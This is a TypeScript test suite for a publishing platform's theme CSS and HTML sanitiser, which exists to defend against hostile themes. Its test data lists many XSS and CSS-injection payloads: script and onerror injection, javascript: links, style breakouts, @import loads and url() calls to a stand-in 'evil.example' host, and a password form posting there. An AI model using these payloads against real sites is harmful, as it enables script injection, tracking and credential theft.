/**
 * The theme cleaner gate (`pnpm publishing:theme:check`).
 *
 * A theme's CSS and HTML are written by an owner or their AI and shown to
 * strangers. This attacks the cleaners in lib/domain/publishing/themes and
 * checks that ordinary design work comes out whole.
 */
import assert from "node:assert/strict";
import { JSDOM } from "jsdom";
import { fillBand } from "../lib/domain/publishing/themes/band-html";
import { cleanCss, cleanGradient } from "../lib/domain/publishing/themes/clean-css";
import { cleanThemeHtml } from "../lib/domain/publishing/themes/clean-html";
import { emptyContent, isVersionCopyName, mergeContent, themeContentSchema } from "../lib/domain/publishing/themes/contract";
import { contentCss, resolveTheme } from "../lib/domain/publishing/themes/resolve";
import { themeWarnings } from "../lib/domain/publishing/themes/warnings";

let checks = 0;
const check = (name: string, run: () => void) => {
  try {
    run();
    checks += 1;
  } catch (error) {
    console.error(`FAIL ${name}`);
    throw error;
  }
};

const IMAGE = "00000000-0000-4000-8000-000000000000";
/** Nothing in the output may name another site, run code or leave the style element. */
const assertContained = (out: string, from: string) => {
  assert.ok(!/evil\.example/i.test(out), `loads from another site: ${from}\n${out}`);
  assert.ok(!/javascript:|<\/?style|<script|expression\(|@import|@font-face/i.test(out), `unsafe: ${from}\n${out}`);
};

const HOSTILE_CSS = [
  `a{background:url(https://evil.example/a)}`,
  `a{background:url("//evil.example/a")}`,
  `a{background:u\\72l(https://evil.example/a)}`,
  `a{background:\\75rl(https://evil.example/a)}`,
  `a{background:image-set("https://evil.example/a" 1x)}`,
  `a{background:-webkit-image-set("https://evil.example/a" 1x)}`,
  `a{background:cross-fade(url(https://evil.example/a), red, 50%)}`,
  `:root{--x:url(https://evil.example/a)} a{background:var(--x)}`,
  `a{background:var(--y, url(https://evil.example/a))}`,
  `a{list-style-image:url(data:image/svg+xml,evil.example)}`,
  `@import "https://evil.example/a.css";`,
  `@import url(https://evil.example/a.css);`,
  `@font-face{font-family:x;src:url(https://evil.example/f)}`,
  `@media screen{@import "https://evil.example/a.css";}`,
  `@supports (background:url(https://evil.example/a)){a{color:red}}`,
  `a{content:"</style><script>alert(1)</script>"}`,
  `a</style><script>alert(1)</script>{color:red}`,
  `a{color:red}</style><img src=x onerror=alert(1)>`,
  `a{width:expression(alert(1))}`,
  `a{behavior:url(https://evil.example/x.htc)}`,
  `a{-moz-binding:url(https://evil.example/x.xml)}`,
  `a{background:url(/api/user/tenants)}`,
  `a{background:url("/theme-media/../api/user/tenants")}`,
  `a{color:red;/*}*/background:url(https://evil.example/a)}`,
];

check("nothing loads from elsewhere or escapes the style sheet", () => {
  for (const input of HOSTILE_CSS) assertContained(cleanCss(input).css, input);
});

check("a theme can't cover the page", () => {
  for (const input of [
    `a{position:fixed}`,
    `a{position:FIXED}`,
    `a{position:sticky}`,
    `a{position:var(--p)}`,
    `a{position:fix\\65 d}`,
    `a{all:unset}`,
  ]) {
    const { css, notes } = cleanCss(input);
    assert.equal(css, "", `${input} -> ${css}`);
    assert.ok(notes.length > 0, `no note for ${input}`);
  }
  assert.match(cleanCss(`a{z-index:2147483647}`).css, /z-index:10\}/);
  assert.ok(!cleanCss(`a{color:red!important}`).css.includes("important"));
});

check("selectors stay inside the page and off protected parts", () => {
  const scope = ".public-route.public-route.public-route";
  for (const selector of ["h1", "*", "html body h1", ":root", "body", ".dark a", "div:has(a) > p", "a::before", "h1, h2"]) {
    const { css } = cleanCss(`${selector}{color:red}`);
    const list = css.slice(0, css.indexOf("{"));
    for (const one of list.split(/,(?![^(]*\))/)) {
      assert.ok(one.startsWith(scope) || one.startsWith(`.dark ${scope}`), `${selector} -> ${one}`);
    }
  }
  assert.ok(cleanCss(`p{color:red}`).css.includes(":not([data-block-type]"), "blocks aren't protected");
  assert.ok(cleanCss(`a::after{color:red}`).css.includes(".th-colophon *,.pub-preview-label)::after"));
  assert.equal(cleanCss(`& a{color:red}`).css, "");
});

check("flashing animations are removed, calm ones stay", () => {
  const frames = "@keyframes f{0%{opacity:0}50%{opacity:1}100%{opacity:0}}";
  for (const use of [
    "a{animation:f .1s infinite}",
    "a{animation-name:f;animation-duration:100ms}",
    "a{animation-name:f} b{animation-duration:.05s}",
    "a{animation:f var(--d) infinite}",
  ]) {
    assert.ok(!/animation(-duration)?:[^;}]*(\.1s|100ms|\.05s|var)/.test(cleanCss(frames + use).css), use);
  }
  assert.match(cleanCss(`${frames}a{animation:f 3s infinite}`).css, /animation:f 3s infinite/);
});

check("ordinary design work comes out whole", () => {
  const input = [
    `@media (max-width: 640px) { h1 { font-size: 2rem } }`,
    `@keyframes rise { from { opacity: 0; transform: translateY(12px) } to { opacity: 1 } }`,
    `.pub-title { animation: rise .6s ease-out both; background: linear-gradient(90deg, #fff 0%, rgb(212 175 87 / 0.4)); }`,
    `.pub-crumbs li + li::before { content: "\\203A"; margin-inline: .5rem; color: color-mix(in oklab, red 40%, white) }`,
    `.pub-band { background-image: url("/theme-media/${IMAGE}"); mask-image: var(--site-logo); width: calc(100% - (2px * 3)) }`,
    `body { font-family: var(--font-newsreader), Georgia, serif; }`,
  ].join("\n");
  const { css, notes } = cleanCss(input);
  assert.deepEqual(notes, [], JSON.stringify(notes));
  for (const piece of ["translateY(12px)", "linear-gradient(", "\\203A", IMAGE, "var(--site-logo)", "@keyframes rise", "Newsreader".toLowerCase()]) {
    assert.ok(css.toLowerCase().includes(piece.toLowerCase()), `lost ${piece}`);
  }
});

check("broken CSS is refused whole, not guessed at", () => {
  const { css, notes } = cleanCss(`a{color:red`);
  assert.equal(css, "");
  assert.equal(notes[0].level, "removed");
});

check("gradients are the only CSS a background layer accepts", () => {
  assert.ok(cleanGradient("linear-gradient(#000, #111)"));
  assert.ok(cleanGradient("radial-gradient(at 50% 0, red, transparent 60%)"));
  for (const bad of ["url(https://evil.example/a)", "linear-gradient(red,blue);x:y", "linear-gradient(red,blue),url(a)", "red"]) {
    assert.equal(cleanGradient(bad), null, bad);
  }
});

const HOSTILE_HTML = [
  `<script>alert(1)</script>`,
  `<img src=x onerror=alert(1)>`,
  `<a href="javascript:alert(1)">a</a>`,
  `<a href="JaVaScRiPt:alert(1)">a</a>`,
  `<a href="//evil.example">a</a>`,
  `<site-home href="javascript:alert(1)">a</site-home>`,
  `<img src="https://evil.example/t.gif">`,
  `<img srcset="https://evil.example/t.gif 1x">`,
  `<div style="background:url(https://evil.example/a)">x</div>`,
  `<div style="position:fixed;inset:0">x</div>`,
  `<svg><use href="https://evil.example/s.svg#a"/></svg>`,
  `<svg><image href="https://evil.example/a.png"/></svg>`,
  `<svg><rect fill="url(https://evil.example/f)"/></svg>`,
  `<svg><a><animate attributeName="href" to="javascript:alert(1)"/></a></svg>`,
  `<svg><style>@import url(https://evil.example/a.css);</style></svg>`,
  `<style>a{background:url(https://evil.example/a)}</style>`,
  `<iframe src="https://evil.example"></iframe>`,
  `<object data="https://evil.example"></object>`,
  `<form action="https://evil.example"><input type="password" name="p"></form>`,
  `<meta http-equiv="refresh" content="0;url=https://evil.example">`,
  `<base href="https://evil.example/">`,
  `<video poster="https://evil.example/p"></video>`,
];

check("band and background HTML can't run, collect or load", () => {
  for (const kind of ["band", "background"] as const) {
    for (const input of HOSTILE_HTML) {
      const { html, css } = cleanThemeHtml(input, kind);
      // A link to another site is allowed to be followed; loading from it is not.
      const out = `${html}\n${css}`;
      assertContained(out, input);
      assert.ok(!/<(form|input|iframe|object|meta|base|script)/i.test(out), `${input} -> ${out}`);
      assert.ok(!/\son[a-z]+=/i.test(out), `${input} -> ${out}`);
      // Only the sealed background frame may pin things; nothing on the page can.
      if (kind === "band") assert.ok(!/position:\s*fixed/i.test(out), `${input} -> ${out}`);
    }
  }
});

check("the sealed background may pin things; the band may not", () => {
  const input = `<style>.a{position:fixed}</style><div class="a" style="position:fixed">x</div>`;
  const back = cleanThemeHtml(input, "background");
  assert.ok(/position:fixed/.test(back.css) && /position:fixed/.test(back.html), `${back.html} ${back.css}`);
  const band = cleanThemeHtml(input, "band");
  assert.ok(!/position/.test(`${band.html}${band.css}`), band.html);
});

check("the band keeps its design and its parts", () => {
  const input = `<div class="bar"><site-home><site-logo></site-logo> <b>Field</b></site-home><site-links class="nav"></site-links><site-breadcrumbs></site-breadcrumbs><site-theme-switch></site-theme-switch><a href="https://example.com">out</a></div>`;
  const cleaned = cleanThemeHtml(input, "band");
  assert.deepEqual(cleaned.notes, [], JSON.stringify(cleaned.notes));
  const filled = fillBand(cleaned.html, {
    name: `<img src=x onerror=alert(1)>`,
    home: "/",
    logo: `/theme-media/${IMAGE}`,
    links: [{ label: `"><script>alert(1)</script>`, href: "/journal" }],
    crumbs: [{ label: "Home", href: "/" }, { label: "Journal" }],
    path: "/journal",
    themeSwitch: true,
  });
  // Names and titles are text, never markup. Parsed, because "<" inside a quoted
  // attribute is harmless.
  const { window } = new JSDOM(filled);
  assert.equal(window.document.querySelectorAll("script,[onerror],img[src='x']").length, 0, filled);
  for (const piece of [`class="pub-site-home"`, `class="pub-logo"`, `class="pub-links"`, `aria-current="page"`, "pub-band-crumbs", "pub-switch-slot", "noopener"]) {
    assert.ok(filled.includes(piece), `missing ${piece}\n${filled}`);
  }
  assert.ok(!/<site-/.test(filled), filled);
});

check("a saved theme's limits", () => {
  assert.deepEqual(emptyContent().band, { arrangement: "theme", sticky: false, html: "" });
  assert.ok(!themeContentSchema.safeParse({ colors: { light: { bg: "red;}</style>" } } }).success);
  assert.ok(!themeContentSchema.safeParse({ layers: [{ image: "../../etc" }] }).success);
  assert.ok(!themeContentSchema.safeParse({ brand: { logoLight: "https://evil.example/a" } }).success);
  const merged = themeContentSchema.parse(
    mergeContent(themeContentSchema.parse({ fonts: { body: "serif" }, sizes: { bodySize: 18 } }), {
      sizes: { column: 700, bodySize: null },
    }),
  );
  assert.deepEqual(merged.sizes, { column: 700 });
  assert.equal(merged.fonts.body, "serif");
});

check("light stays light and dark stays dark", () => {
  const content = themeContentSchema.parse({ colors: { light: { bg: "#000000" }, dark: { bg: "#ffffff" } } });
  const { theme, notes } = resolveTheme("classic", content);
  assert.equal(theme.light.bg, "#ffffff");
  assert.equal(theme.dark.bg, "#111316");
  assert.equal(notes.length, 2);
});

check("hard-to-read choices warn and are still applied", () => {
  const content = themeContentSchema.parse({ colors: { light: { body: "#eeeeee" } }, sizes: { bodySize: 13 } });
  const { theme } = resolveTheme("classic", content);
  assert.equal(theme.light.body, "#eeeeee");
  const parts = themeWarnings(theme, content).map((note) => note.part);
  assert.ok(parts.includes("light text") && parts.includes("text size"), parts.join());
  assert.match(contentCss(content), /font-size:13px/);
});

check("copies made to keep a version are recognized", () => {
  for (const name of ["Orchard v2", "Orchard (backup)", "Orchard 2026-12-30", "orchard 2"]) {
    assert.ok(isVersionCopyName(name, ["Orchard"]), name);
  }
  for (const name of ["Orchard Night", "Winter", "Orchard"]) assert.ok(!isVersionCopyName(name, ["Orchard"]), name);
});

console.log(`✓ theme cleaner: ${checks} checks passed`);
